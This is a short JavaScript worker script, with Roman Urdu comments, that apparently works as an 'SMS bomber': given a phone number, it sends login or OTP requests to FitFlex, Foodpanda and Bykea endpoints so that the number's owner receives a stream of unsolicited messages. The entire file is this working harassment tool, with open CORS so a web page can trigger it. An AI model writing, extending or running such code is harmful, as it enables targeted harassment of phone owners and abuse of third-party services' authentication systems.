export default {
  async fetch(request) {
    // CORS headers taake aapki HTML site connect ho sakay
    const corsHeaders = {
      "Access-Control-Allow-Origin": "*",
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type",
    };

    if (request.method === "OPTIONS") return new Response(null, { headers: corsHeaders });

    const url = new URL(request.url);
    const num = url.searchParams.get("num");
    if (!num) return new Response("Number missing", { status: 400, headers: corsHeaders });

    const target = num.slice(-10); // Format: 3xxxxxxxxx
    let results = { success: 0, failed: 0 };

    // --- APIs List Including FitFlex ---
    const apis = [
      {
        name: "FitFlex",
        url: "https://api.fitflexapp.com/api/v1/auth/login",
        method: "POST",
        body: { phone: "92" + target },
        type: "json"
      },
      {
        name: "Foodpanda",
        url: "https://www.foodpanda.pk/api/v1/login/check_user",
        method: "POST",
        body: { phone: "+92" + target },
        type: "json"
      },
      {
        name: "Bykea",
        url: "https://api.bykea.com/v1/users/login",
        method: "POST",
        body: { mobile: "92" + target },
        type: "json"
      }
    ];

    // --- Execution ---
    for (let api of apis) {
      try {
        await fetch(api.url, {
          method: api.method,
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(api.body)
        });
        results.success++;
      } catch (e) {
        results.failed++;
      }
    }

    return new Response(JSON.stringify(results), { headers: corsHeaders });
  }
};
